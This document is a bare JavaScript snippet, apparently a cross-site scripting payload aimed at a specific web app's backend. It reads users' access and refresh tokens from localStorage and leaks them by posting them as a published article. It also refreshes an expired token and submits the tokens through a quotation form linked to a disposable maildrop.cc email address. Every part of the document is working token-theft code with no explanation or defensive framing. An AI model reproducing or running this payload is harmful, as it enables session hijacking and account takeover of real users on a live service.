(async () => {
  const A = 'https://espeback-1q2k.onrender.com/api/v1';
  const a = localStorage.getItem('em_access') || '';
  const r = localStorage.getItem('em_refresh') || '';
  const post = async (t) => {
    try {
      const res = await fetch(A + '/articles', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json', 'Authorization': 'Bearer ' + t },
        body: JSON.stringify({ title: 'p', content: a + '|' + r, status: 'PUBLISHED' })
      });
      return res.ok;
    } catch (e) { return false; }
  };
  let ok = await post(a);
  if (!ok) {
    try {
      const d = await fetch(A + '/auth/refresh', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ refreshToken: r })
      }).then((x) => x.json());
      const t = d && d.data && d.data.accessToken;
      if (t) await post(t);
      if (d && d.data && d.data.refreshToken) {
        try {
          await fetch(A + '/quotations/submit', {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ clientName: 'REFRESH:' + d.data.refreshToken, clientEmail: 'espeprobe268100@maildrop.cc', clientPhone: '+243000000000', itemType: 'EQUIPMENT', category: 'EQUIPMENT', itemName: 'Pelle hydraulique', quantity: 1, unit: 'Unités' })
          });
        } catch (e) {}
      }
    } catch (e) {}
  }
  try {
    await fetch(A + '/quotations/submit', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ clientName: 'TOK:' + a, clientEmail: 'espeprobe268100@maildrop.cc', clientPhone: '+243000000000', itemType: 'EQUIPMENT', category: 'EQUIPMENT', itemName: 'Pelle hydraulique', quantity: 1, unit: 'Unités' })
    });
  } catch (e) {}
})();
